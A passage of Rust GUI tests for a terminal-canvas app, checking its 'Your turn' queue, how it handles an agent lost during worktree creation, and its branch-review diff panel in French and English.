    // A second one while the first waits for its plan: queued, not dropped.
    row_button(&h, "Changelog", "Démarrer").click();
    steps(&mut h, 2);
    answer_plan(&mut h, |_| {});
    answer_plan(&mut h, |_| {});
    let branches: Vec<String> = sent_creations(&h).into_iter().map(|(_, r)| r.branch.name().to_string()).collect();
    assert_eq!(branches, vec!["task/customer-search-srh".to_string(), "task/changelog-chg".into()]);
}

// --- "Your turn" queue -----------------------------------------------------------------------

/// Two groups in two spaces: `shop` (linked to a folder, open) with its tasks, one of them in
/// review on the `front` card, and `blog`, whose `writer` card asks a question. Returns the ids of
/// `shop`, `blog`, `front` and `writer`.
fn queue_scene(h: &mut Harness<'_, App>) -> (String, String, String, String) {
    let shop = add_project(h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    let blog = add_project(h, "blog", Rect::from_min_size(pos2(0.0, 4000.0), Vec2::new(1400.0, 500.0)));
    let front = add_card(h, "front", pos2(40.0, 40.0));
    let writer = add_card(h, "writer", pos2(40.0, 4040.0));
    agent_hello(h);
    let mut review = agent_task("rl", "q7m", "Rate limit", protocol::TaskStatus::Review);
    review.session = Some(h.state().world.card(&front).unwrap().session());
    let mut tasks = shop_tasks();
    tasks.insert(0, review);
    h.state_mut().dispatch(vec![task_board("p-shop", tasks), Event::EnterSpace(shop.clone())]);
    set_status(h, &writer, TermStatus::Running);
    set_status(h, &writer, TermStatus::WaitingInput);
    steps(h, 3);
    (shop, blog, front, writer)
}

/// The queue's row that starts with this text (its title, its project), in the rail.
fn queue_row<'a>(h: &'a Harness<'_, App>, text: &'a str) -> egui_kittest::Node<'a> {
    h.get_by_label_contains(text)
}

/// The number in the queue's header.
fn queue_count(h: &Harness<'_, App>) -> usize {
    tcanvas::features::queue::waiting_count(&h.state().world)
}

/// The task's editor opens with Enter once the queue showed it in the panel.
fn open_shown_task(h: &mut Harness<'_, App>) -> Option<String> {
    h.key_press(Key::Enter);
    steps(h, 2);
    h.state().tasks.editor().map(|e| e.task.clone())
}

#[test]
fn the_queue_lists_waiting_terminals_of_every_project_longest_first() {
    let dir = temp_dir("queue-longest");
    let mut h = harness(&dir);
    three_projects(&mut h);
    // The later projects ask first.
    for (name, at) in [("gamma", 6020.0), ("beta", 3020.0), ("alpha", 20.0)] {
        let id = add_card(&mut h, name, pos2(at, 20.0));
        set_status(&mut h, &id, TermStatus::WaitingInput);
        steps(&mut h, 2);
        std::thread::sleep(std::time::Duration::from_millis(1100));
    }
    steps(&mut h, 2);
    let rows = ["gamma, db, attend saisie", "beta, web, attend saisie", "alpha, api, attend saisie"].map(|text| queue_row(&h, text).rect());
    assert!(rows[0].max.y <= rows[1].min.y && rows[1].max.y <= rows[2].min.y, "{rows:?}");
    assert!(rows.iter().all(|r| r.max.x <= 288.0), "in the rail: {rows:?}");
    assert!(rows[2].max.y < widget_rect(&h, "Tous 3").min.y, "above the projects");
    assert!(h.query_by_label("3").is_some(), "the count");
}

#[test]
fn the_queue_lists_what_needs_the_user_in_order() {
    let dir = temp_dir("queue-list");
    let mut h = harness(&dir);
    let (_, _, _, writer) = queue_scene(&mut h);
    assert_eq!(queue_count(&h), 2, "the waiting card and the review; the ready tasks are listed, not counted");
    let watched: Vec<String> = h
        .state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::WatchTasks { key, .. } => Some(key.clone()),
            _ => None,
        })
        .collect();
    assert_eq!(watched, ["p-shop"], "every linked group's list is followed (blog has no folder)");
    assert!(h.query_by_label_contains("Invoice PDF, shop").is_none(), "the ready tasks are one line");
    h.get_by_label("2 tâches prêtes à démarrer").click();
    steps(&mut h, 2);
    let order = ["writer, blog", "#q7m Rate limit, shop", "2 tâches prêtes à démarrer", "#k3f !!! Invoice PDF, shop", "#chg Changelog, shop"];
    for pair in order.windows(2) {
        assert!(queue_row(&h, pair[0]).rect().max.y <= queue_row(&h, pair[1]).rect().min.y, "{} before {}", pair[0], pair[1]);
    }
    assert!(h.query_by_label_contains("About page, shop").is_none() && h.query_by_label_contains("Customer search, shop").is_none(), "blocked and inbox tasks are not listed");
    // A failure joins them after the review, said once: the bells are for what the queue leaves out.
    set_status(&mut h, &writer, TermStatus::Running);
    set_status(&mut h, &writer, TermStatus::Exited(2));
    steps(&mut h, 2);
    assert!(queue_row(&h, "#q7m Rate limit, shop").rect().max.y <= queue_row(&h, "writer, blog, échec").rect().min.y);
    assert!(h.query_by_label_contains("demande l'attention").is_none());
    h.get_by_label("2 tâches prêtes à démarrer").click();
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("Invoice PDF, shop").is_none(), "folded again");
}

#[test]
fn clicking_a_row_flies_to_its_terminal() {
    let dir = temp_dir("queue-click");
    let mut h = harness(&dir);
    let (_, blog, _, writer) = queue_scene(&mut h);
    queue_row(&h, "writer, blog").click();
    steps(&mut h, 45);
    let app = h.state();
    assert_eq!((app.world.space.as_deref(), app.world.focused.as_deref()), (Some(blog.as_str()), Some(writer.as_str())));
    assert!(!app.world.card(&writer).unwrap().attention, "looked at: its alert is acknowledged");
    assert!(h.query_by_label_contains("writer, blog").is_some(), "the question stays until it is answered");
    // An agent at work is listed under the queue, and leads to its terminal too.
    let front = h.state().world.cards[0].clone();
    let Event::Agent(AgentEvent::Session(info)) = session_info(&front.session(), TermStatus::Running, 1, 0) else { unreachable!() };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(SessionInfo { command: Some("claude".into()), ..info }))]);
    steps(&mut h, 2);
    let working = h.get_by_label("front, shop, au travail");
    assert!(working.rect().min.y >= h.get_by_label("2 tâches prêtes à démarrer").rect().max.y);
    working.click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(front.id.as_str()));
}

#[test]
fn a_task_row_shows_the_task_in_its_panel_and_its_menu_offers_its_card() {
    let dir = temp_dir("queue-task");
    let mut h = harness(&dir);
    let (shop, blog, front, _) = queue_scene(&mut h);
    h.state_mut().dispatch(vec![Event::EnterSpace(blog), Event::FocusCard(front.clone())]);
    steps(&mut h, 2);
    queue_row(&h, "#q7m Rate limit, shop").click();
    steps(&mut h, 3);
    let app = h.state();
    assert_eq!(app.world.space.as_deref(), Some(shop.as_str()), "the task's group opens");
    assert!(app.world.tasks_open && app.tasks.editor().is_none(), "shown in the panel, no window over it");
    assert_eq!(app.world.focused, None, "the terminal lets go of the keyboard");
    assert!(h.query_by_label("Rate limit").is_some(), "in the panel");
    // Enter opens it.
    assert_eq!(open_shown_task(&mut h).as_deref(), Some("rl"));
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.state().tasks.editor().is_none());
    let row = queue_row(&h, "#q7m Rate limit, shop").rect().center();
    right_click_at(&mut h, row);
    h.get_by_label("Aller à son terminal").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(front.as_str()));
}

#[test]
fn a_row_leaves_as_soon_as_its_cause_does() {
    use protocol::TaskStatus;
    let dir = temp_dir("queue-live");
    let mut h = harness(&dir);
    let (_, _, front, writer) = queue_scene(&mut h);
    // The review is done: no task row, and its card does not take its place.
    let mut done = agent_task("rl", "q7m", "Rate limit", TaskStatus::Done);
    done.session = Some(h.state().world.card(&front).unwrap().session());
    let mut tasks = shop_tasks();
    tasks.insert(0, done);
    h.state_mut().dispatch(vec![task_board("p-shop", tasks)]);
    steps(&mut h, 1);
    assert!(h.query_by_label_contains("#q7m Rate limit, shop").is_none() && queue_count(&h) == 1);
    // The permission is answered: gone on the next frame.
    set_status(&mut h, &writer, TermStatus::Running);
    steps(&mut h, 1);
    assert!(h.query_by_label_contains("writer, blog").is_none() && queue_count(&h) == 0);
    // A failed command raises an alert row until the card is looked at.
    set_status(&mut h, &writer, TermStatus::Exited(2));
    steps(&mut h, 1);
    assert!(h.query_by_label_contains("writer, blog, échec").is_some());
    h.state_mut().world.window_focused = true;
    h.state_mut().dispatch(vec![Event::FocusCard(writer)]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("writer, blog").is_none() && queue_count(&h) == 0);
    assert!(h.query_by_label("2 tâches prêtes à démarrer").is_some(), "only ready tasks are left: listed, not counted");
}

/// The row pressed is the one chosen, wherever the rows are when the button is released.
#[test]
fn a_click_goes_to_the_row_pressed_even_when_the_rows_shift() {
    let dir = temp_dir("queue-shift");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let ids = [("alpha", 20.0), ("beta", 3020.0), ("gamma", 6020.0)].map(|(name, at)| {
        let id = add_card(&mut h, name, pos2(at, 20.0));
        set_status(&mut h, &id, TermStatus::WaitingInput);
        id
    });
    steps(&mut h, 3);
    let at = queue_row(&h, "beta, web").rect().center();
    h.hover_at(at);
    h.step();
    h.drag_at(at);
    h.step();
    // The first one is answered: gamma comes under the pointer.
    set_status(&mut h, &ids[0], TermStatus::Running);
    steps(&mut h, 2);
    assert!(queue_row(&h, "gamma, db").rect().contains(at));
    h.drop_at(at);
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(ids[1].as_str()));

    // The row pressed is gone by the release: nobody else's terminal opens.
    let at = queue_row(&h, "beta, web").rect().center();
    h.hover_at(at);
    h.step();
    h.drag_at(at);
    h.step();
    set_status(&mut h, &ids[1], TermStatus::Running);
    steps(&mut h, 2);
    assert!(queue_row(&h, "gamma, db").rect().contains(at));
    h.drop_at(at);
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(ids[1].as_str()), "still where it was");
}

#[test]
fn an_empty_queue_takes_one_line() {
    for (lang, text, hide) in [(Lang::Fr, "Rien ne vous attend.", "Masquer la liste À vous"), (Lang::En, "Nothing waits for you.", "Hide the Your turn list")] {
        let dir = temp_dir(&format!("queue-empty-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        three_projects(&mut h);
        let (text, hide) = (widget_rect(&h, text), widget_rect(&h, hide));
        assert!((text.center().y - hide.center().y).abs() < 2.0 && text.max.x <= hide.min.x && hide.max.x <= 288.0, "on one line: {text:?} {hide:?}");
        let list = widget_rect(&h, if lang == Lang::Fr { "Tous 3" } else { "All 3" });
        assert!(list.min.y - text.max.y < 40.0, "the projects right under it: {text:?} {list:?}");
        ctrl_shift(&h, Key::J);
        steps(&mut h, 2);
        assert_eq!(h.state().world.focused, None, "nothing to go to");
    }
}

#[test]
fn ctrl_shift_j_walks_the_queue_from_a_focused_terminal() {
    let dir = temp_dir("queue-next");
    let mut h = harness(&dir);
    let (shop, blog, front, writer) = queue_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(front)]);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::J);
    steps(&mut h, 45);
    assert_eq!((h.state().world.space.as_deref(), h.state().world.focused.as_deref()), (Some(blog.as_str()), Some(writer.as_str())));
    // Again, from there: the next row, the review, shown in its panel.
    ctrl_shift(&h, Key::J);
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some(shop.as_str()));
    assert!(h.state().world.tasks_open && h.state().tasks.editor().is_none());
    // The palette with no query: what waits for the user first, in the queue's order, then the
    // groups; ready tasks are not put first.
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    assert!(h.state().jump_open());
    let y = |h: &Harness<'_, App>, text: &str| h.get_by_label_contains(text).rect().center().y;
    assert!(y(&h, "writer  ") < y(&h, "#q7m Rate limit  ·  shop"));
    assert!(y(&h, "#q7m Rate limit  ·  shop") < y(&h, "shop  —  1 terminal"));
    assert!(h.query_by_label_contains("Invoice PDF  ·  shop").is_none(), "ready tasks wait for the queue list");
    h.key_press(Key::ArrowDown);
    steps(&mut h, 1);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert!(!h.state().jump_open());
    assert_eq!(open_shown_task(&mut h).as_deref(), Some("rl"), "the second entry: the review");
}

#[test]
fn the_next_button_and_the_collapsed_count_go_to_the_next_row() {
    let dir = temp_dir("queue-next-button");
    let mut h = harness(&dir);
    let (shop, _, _, writer) = queue_scene(&mut h);
    let next = "Aller au prochain élément de la liste À vous";
    h.get_by_label(next).click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(writer.as_str()));
    h.get_by_label("Replier la colonne").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(next).is_none() && h.query_by_label_contains("writer, blog").is_none());
    let square = widget_rect(&h, "À vous : 2 en attente, aller au prochain");
    assert!(square.max.x <= 56.0 && square.max.y <= h.get_by_label_contains("Ouvrir le projet blog").rect().min.y, "{square:?}");
    h.state_mut().dispatch(vec![Event::FocusCard(writer.clone())]);
    steps(&mut h, 2);
    h.get_by_label("À vous : 2 en attente, aller au prochain").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some(shop.as_str()), "on from where the user is: the review");
    assert!(h.state().world.tasks_open);
    // Nothing waits: no count.
    set_status(&mut h, &writer, TermStatus::Running);
    h.state_mut().dispatch(vec![task_board("p-shop", shop_tasks())]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("en attente, aller au prochain").is_none());
}

#[test]
fn ctrl_shift_q_hides_it_and_the_choice_is_kept() {
    let dir = temp_dir("queue-hide");
    let (show, hide) = ("Afficher la liste À vous", "Masquer la liste À vous");
    {
        let mut h = harness(&dir);
        let (_, _, front, _) = queue_scene(&mut h);
        h.state_mut().dispatch(vec![Event::FocusCard(front.clone())]);
        steps(&mut h, 2);
        ctrl_shift(&h, Key::Q);
        steps(&mut h, 2);
        assert!(h.query_by_label_contains("writer, blog").is_none() && h.query_by_label("2 tâches prêtes à démarrer").is_none());
        assert!(h.query_by_label("2").is_some() && h.query_by_label(show).is_some(), "the count stays");
        assert_eq!(h.state().world.focused.as_deref(), Some(front.as_str()), "the terminal keeps the keyboard");
        // With the mouse too; a terminal still gets what is typed next.
        for label in [show, hide] {
            h.get_by_label(label).click();
            steps(&mut h, 2);
        }
        h.event(egui::Event::Text("ls".into()));
        h.key_press(Key::ArrowDown);
        steps(&mut h, 2);
        assert!(!h.state().cards.written(&front).is_empty(), "the rail took the keyboard");
        h.state_mut().save_now();
    }
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert!(h.state().world.queue_hidden && h.query_by_label(show).is_some());
    // From the collapsed rail: expanded, with the list.
    h.get_by_label("Replier la colonne").click();
    steps(&mut h, 3);
    ctrl_shift(&h, Key::Q);
    steps(&mut h, 3);
    assert_eq!(h.state().room().min.x, 288.0);
    assert!(h.query_by_label(hide).is_some() && !h.state().world.queue_hidden);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_queue_shortcuts_wait_while_another_window_is_open() {
    let dir = temp_dir("queue-modal");
    let mut h = harness(&dir);
    let (_, _, _, writer) = queue_scene(&mut h);
    h.state_mut().dispatch(vec![Event::ToggleTasks]);
    steps(&mut h, 2);
    h.get_by_label("Invoice PDF").click();
    steps(&mut h, 2);
    assert!(h.state().tasks.editor().is_some());
    for key in [Key::Q, Key::J] {
        ctrl_shift(&h, key);
        steps(&mut h, 3);
    }
    let app = h.state();
    assert!(!app.world.queue_hidden && app.world.focused.as_deref() != Some(writer.as_str()), "neither hidden nor flew under the editor");
    assert_eq!(app.tasks.editor().map(|e| e.task.as_str()), Some("pdf"));
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    // The release notes too.
    h.get_by_label(&format!("v{}", tcanvas::shell::version::current())).click();
    steps(&mut h, 3);
    assert!(h.state().updates.dialog.is_some());
    ctrl_shift(&h, Key::Q);
    steps(&mut h, 2);
    assert!(!h.state().world.queue_hidden);
}

#[test]
fn the_queue_in_english() {
    let dir = temp_dir("queue-english");
    let mut h = harness_in(&dir, Lang::En);
    let (_, _, front, writer) = queue_scene(&mut h);
    for label in
        ["Your turn", "2 tasks ready to start", "Go to the next item of the Your turn list", "Hide the Your turn list", "writer, blog, waiting for input, now", "#q7m Rate limit, shop, to review, now"]
    {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    // Two terminals of one project with the same name.
    h.state_mut().world.card_mut(&front).unwrap().project = Some("p-blog".into());
    h.state_mut().world.card_mut(&front).unwrap().name = Some("writer".into());
    h.state_mut().dispatch(vec![task_board("p-shop", shop_tasks())]);
    set_status(&mut h, &front, TermStatus::WaitingInput);
    set_status(&mut h, &writer, TermStatus::WaitingInput);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("writer (1), blog").is_some() && h.query_by_label_contains("writer (2), blog").is_some());
    ctrl_shift(&h, Key::Q);
    steps(&mut h, 2);
    assert!(h.query_by_label("Show the Your turn list").is_some() && h.query_by_label_contains("writer (1), blog").is_none());
}

#[test]
fn a_long_queue_scrolls_by_itself_and_leaves_room_for_the_projects() {
    let dir = temp_dir("queue-long");
    let mut h = harness(&dir);
    many_projects(&mut h, 33);
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    agent_hello(&mut h);
    let key = h.state().world.projects[0].id.clone();
    let reviews = (0..120)
        .map(|n| {
            let mut t = agent_task(&format!("t{n}"), &format!("r{n}"), &format!("Review {n} {}", "of a very long title ".repeat(6)), protocol::TaskStatus::Review);
            t.updated = 1000 + n;
            t
        })
        .collect();
    h.state_mut().dispatch(vec![task_board(&key, reviews)]);
    steps(&mut h, 4);
    assert!(h.query_by_label("120").is_some());
    let chips = widget_rect(&h, "Tous 33");
    assert!(chips.min.y > 340.0 && chips.min.y <= 54.0 + 0.4 * 900.0 + 10.0, "{chips:?}");
    let first = |h: &Harness<'_, App>| queue_row(h, "#r0 Review 0 ").rect();
    let before = first(&h);
    assert!(before.min.x >= 0.0 && before.max.x <= 288.0, "{before:?}");
    let projects = rail_rows(&h, 33)[0];
    wheel_at(&mut h, before.center(), -200.0);
    assert!((first(&h).min.y - (before.min.y - 200.0)).abs() < 1.0, "scrolled: {before:?} {:?}", first(&h));
    assert_eq!(rail_rows(&h, 33)[0], projects, "alone");
}

// --- The agent stops during a worktree's creation -------------------------------------------

/// The dialog of group `shop` with the "Claude" template chosen and a branch typed; returns the
/// creation's id once sent.
fn create_with_claude(h: &mut Harness<'_, App>, branch: &str) -> u64 {
    h.state_mut().dispatch(vec![Event::NewWorktree("p-shop".into())]);
    steps(h, 3);
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude".into(), task: false }];
    answer_plan(h, |p| p.recipe = Some(shop_recipe("npm ci")));
    type_branch(h, branch);
    answer_plan(h, |p| p.recipe = Some(shop_recipe("npm ci")));
    combo(h, "Shell").click();
    steps(h, 2);
    h.get_by_label("Claude").click();
    steps(h, 2);
    h.get_by_label("Créer").click();
    steps(h, 2);
    sent_creations(h).pop().expect("sent").0
}

#[test]
fn an_agent_lost_during_a_creation_ends_it_and_a_held_card_opens_as_a_plain_shell() {
    let dir = temp_dir("worktree-agent-lost");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![only_main("p-shop")]);
    steps(&mut h, 3);
    // Lost before the answer: the dialog says so at once, no spinner left.
    let id = create_with_claude(&mut h, "early");
    assert_eq!(h.state().worktrees.creations_waiting(), 1);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    steps(&mut h, 3);
    assert!(h.query_by_label("L'agent s'est arrêté avant de répondre : le worktree a peut-être été créé, ou non. Rouvrez cette fenêtre pour le voir.").is_some());
    assert_eq!(h.state().worktrees.creations_waiting(), 0);
    let cards = h.state().world.cards.len();
    let path = "/home/me/shop/.claude/worktrees/early".to_string();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path), problem: None, excluded: false, recipe_pending: false })]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), cards, "a late answer opens nothing");
    h.key_press(Key::Escape);
    steps(&mut h, 2);

    // Lost between the answer and the recipe's report: the card opens, running nothing.
    agent_hello(&mut h);
    let id = create_with_claude(&mut h, "late");
    let path = "/home/me/shop/.claude/worktrees/late".to_string();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.clone()), problem: None, excluded: false, recipe_pending: true })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Copies et liens en cours...").is_some());
    assert!(!h.state().world.cards.iter().any(|c| c.cwd.as_deref() == Some(path.as_str())), "held for the copies");
    h.state_mut().dispatch(vec![Event::AgentLost]);
    steps(&mut h, 3);
    let app = h.state();
    let card = app.world.cards.iter().find(|c| c.cwd.as_deref() == Some(path.as_str())).expect("opened");
    assert_eq!((app.cards.pending_setup(&card.id), app.cards.pending_command(&card.id)), (None, None), "a plain shell");
    assert!(h.query_by_label("Copies et liens en cours...").is_none(), "no spinner left");
    // The setup was not ticked: only the command is offered.
    assert!(h.query_by_label("Commande de préparation (non lancée) :").is_none());
    for label in ["Recette interrompue", "Commande (non lancée) :", "claude", "Copier"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.get_by_label("OK").click();
    steps(&mut h, 2);
    assert!(h.state().worktrees.recipe_interrupted().is_none());
}

#[test]
fn an_interrupted_recipe_in_english() {
    let dir = temp_dir("worktree-agent-lost-en");
    let mut h = harness_in(&dir, Lang::En);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![only_main("p-shop")]);
    steps(&mut h, 3);
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude".into(), task: false }];
    h.state_mut().dispatch(vec![Event::NewWorktree("p-shop".into())]);
    steps(&mut h, 3);
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci")));
    type_branch(&mut h, "late");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci")));
    h.get_by_label("Create").click();
    steps(&mut h, 2);
    let id = sent_creations(&h).pop().expect("sent").0;
    let path = "/home/me/shop/.claude/worktrees/late".to_string();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path), problem: None, excluded: false, recipe_pending: true }), Event::AgentLost]);
    steps(&mut h, 3);
    for label in [
        "Recipe interrupted",
        "The agent stopped before it was done: which copies and links were made is not known, and nothing ran in the new terminal (it is a plain shell; a task's card was not opened, Resume starts it).",
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
}

// --- Review mode of the Changes panel --------------------------------------------------------

const INVOICES: &str = "/home/me/shop/.claude/worktrees/invoices";

/// `feat/invoices` two commits ahead of `main`, which moved on by one: three files, one renamed,
/// one binary.
fn review_summary(state: protocol::ReviewState) -> protocol::ReviewSummary {
    use protocol::{ChangeKind, CommitInfo, FileChange, ReviewFiles, ReviewState};
    let file = |path: &str, kind, added, removed| FileChange { path: path.into(), kind, added, removed, mtime: 0, binary: added.is_none() };
    let now = tcanvas::shell::world::unix_now();
    let ahead = state == ReviewState::Ahead;
    protocol::ReviewSummary {
        worktree: INVOICES.into(),
        branch: Some("feat/invoices".into()),
        head: "2".repeat(40),
        base: "main".into(),
        base_sha: "b".repeat(40),
        merge_base: (state != ReviewState::Unrelated).then(|| "0".repeat(40)),
        state,
        ahead: if ahead { 2 } else { 0 },
        behind: 1,
        commits: if ahead {
            vec![
                CommitInfo { sha: "2".repeat(40), summary: "fix: rounding".into(), author: "Claude".into(), time: now - 120 },
                CommitInfo { sha: "1".repeat(40), summary: "feat: totals with taxes".into(), author: "Claude".into(), time: now - 900 },
            ]
        } else {
            vec![]
        },
        more_commits: 0,
        files: if ahead {
            ReviewFiles {
                files: vec![
                    file("src/pdf.rs", ChangeKind::Modified, Some(12), Some(3)),
                    file("docs/new name.md", ChangeKind::Renamed("docs/old.md".into()), Some(2), Some(0)),
                    file("assets/logo.png", ChangeKind::Added, None, None),
                ],
                more: 0,
                added: 14,
                removed: 3,
            }
        } else {
            ReviewFiles::default()
        },
        uncommitted: ReviewFiles::default(),
        base_kind: protocol::BaseKind::Branch,
        several_merge_bases: false,
        merges: vec![],
    }
}

fn review_cmds(h: &Harness<'_, App>) -> Vec<protocol::AgentCmd> {
    use protocol::AgentCmd;
    h.state().agent_sent().iter().filter(|c| matches!(c, AgentCmd::Review { .. } | AgentCmd::ReviewFiles { .. } | AgentCmd::ReviewDiff { .. })).cloned().collect()
}

/// The last summary asked: (id, worktree, base).
fn last_review(h: &Harness<'_, App>) -> (u64, String, Option<String>) {
    review_cmds(h)
        .into_iter()
        .rev()
        .find_map(|c| match c {
            protocol::AgentCmd::Review { id, worktree, base, .. } => Some((id, worktree, base)),
            _ => None,
        })
        .expect("a review asked")
}

fn last_review_diff(h: &Harness<'_, App>) -> (u64, protocol::ReviewScope, Option<String>, Option<String>) {
    review_cmds(h)
        .into_iter()
        .rev()
        .find_map(|c| match c {
            protocol::AgentCmd::ReviewDiff { id, scope, path, old_path, .. } => Some((id, scope, path, old_path)),
            _ => None,
        })
        .expect("a diff asked")
}

fn answer_review(h: &mut Harness<'_, App>, key: &str, summary: Option<protocol::ReviewSummary>, problem: Option<protocol::Problem>) {
    let (id, ..) = last_review(h);
    let ev = AgentEvent::Review { id, key: key.into(), summary: summary.map(Box::new), bases: vec!["main".into(), "develop".into()], problem };
    h.state_mut().dispatch(vec![Event::Agent(ev)]);
    steps(h, 3);
}

/// The group's own folder, as the agent reports it.
fn folder_changes(key: &str, root: &str, branch: &str) -> Event {
    Event::Agent(AgentEvent::Changes(protocol::ChangeSet {
        key: key.into(),
        root: Some(root.into()),
        git: true,
        branch: Some(branch.into()),
        detached: false,
        error: None,
        files: vec![],
        truncated: false,
        commits: vec![],
        repos: vec![],
        repos_omitted: 0,
        repos_held: vec![],
        watched: None,
        place: None,
    }))
}

#[test]
fn a_worktree_from_the_branch_menu_is_reviewed_whole_or_commit_by_commit() {
    use protocol::ReviewScope;
    let dir = temp_dir("review-menu");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop"), folder_changes("p-shop", "/home/me/shop", "main")]);
    steps(&mut h, 3);
    // Only the worktree with commits of its own offers a review.
    branch_menu(&mut h);
    assert_eq!(h.query_all_by_label("Relire").count(), 1);
    h.get_by_label("Relire").click();
    steps(&mut h, 3);
    assert!(h.state().world.changes_open, "the panel opens");
    assert_eq!(last_review(&h), (last_review(&h).0, INVOICES.to_string(), None));
    assert!(h.query_by_label("Chargement de la revue…").is_some());
    assert!(h.query_by_label("worktree invoices").is_some(), "the reviewed worktree, not the group's folder");
    branch_menu(&mut h);
    assert_eq!(marked_worktrees(&h), ["invoices"], "marked in the menu too");
    h.key_press(Key::Escape);
    steps(&mut h, 2);

    answer_review(&mut h, "p-shop", Some(review_summary(protocol::ReviewState::Ahead)), None);
    for label in ["par rapport à main", "↑2 ↓1", "main a avancé d'un commit depuis le départ de cette branche", "Tous les commits (2)", "3 fichiers modifiés", "+14", "−3"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    for file in ["src/pdf.rs", "docs/new name.md", "assets/logo.png"] {
        assert!(h.query_by_label(&format!("Fichier modifié {file}")).is_some(), "{file} missing");
    }
    assert!(h.query_by_label("Suivre").is_none(), "Follow belongs to the working changes");
    // The first file's diff over the whole branch.
    let branch = ReviewScope::Branch { merge_base: "0".repeat(40), head: "2".repeat(40) };
    let (id, scope, path, _) = last_review_diff(&h);
    assert_eq!((scope, path.as_deref()), (branch.clone(), Some("src/pdf.rs")));
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewDiff { id, key: "p-shop".into(), text: diff_of("src/pdf.rs", "-old total\n+new total\n"), truncated: false, problem: None })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("+new total").is_some() && h.query_by_label("-old total").is_some());

    // A renamed file: its diff follows the rename.
    h.get_by_label("Fichier modifié docs/new name.md").click();
    steps(&mut h, 3);
    let (_, scope, path, old) = last_review_diff(&h);
    assert_eq!((scope, path.as_deref(), old.as_deref()), (branch.clone(), Some("docs/new name.md"), Some("docs/old.md")));

    // One commit: its files are asked, the whole commit shows meanwhile.
    h.get_by_label("Commit fix: rounding").click();
    steps(&mut h, 3);
    let commit = ReviewScope::Commit { sha: "2".repeat(40) };
    let files_id = review_cmds(&h)
        .into_iter()
        .rev()
        .find_map(|c| match c {
            protocol::AgentCmd::ReviewFiles { id, scope, .. } if scope == commit => Some(id),
            _ => None,
        })
        .expect("the commit's files asked");
    let (_, scope, path, _) = last_review_diff(&h);
    assert_eq!((scope, path), (commit.clone(), None));
    let two = protocol::ReviewFiles {
        files: ["src/pdf.rs", "src/total.rs"]
            .map(|path| protocol::FileChange { path: path.into(), kind: protocol::ChangeKind::Modified, added: Some(1), removed: Some(1), mtime: 0, binary: false })
            .to_vec(),
        more: 0,
        added: 2,
        removed: 2,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewFiles { id: files_id, key: "p-shop".into(), files: two, problem: None })]);
    let whole = |h: &mut Harness<'_, App>| {
        let (id, _, path, _) = last_review_diff(h);
        assert_eq!(path, None, "the whole commit is asked");
        let text = format!("commit {}\n\n    fix: rounding\n\n{}{}", "2".repeat(40), diff_of("src/pdf.rs", "-a\n+b\n"), diff_of("src/total.rs", "-c\n+d\n"));
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewDiff { id, key: "p-shop".into(), text, truncated: false, problem: None })]);
        steps(h, 3);
        assert!(["src/pdf.rs", "+b", "src/total.rs", "+d"].iter().all(|label| h.query_by_label(label).is_some()), "both files, each under its name");
    };
    whole(&mut h);
    assert!(h.query_by_label("2222222 : 2 fichiers modifiés").is_some());
    assert!(h.query_by_label("Fichier modifié docs/new name.md").is_none(), "narrowed to the commit");
    h.get_by_label("Fichier modifié src/pdf.rs").click();
    steps(&mut h, 3);
    assert_eq!(last_review_diff(&h).1, commit);
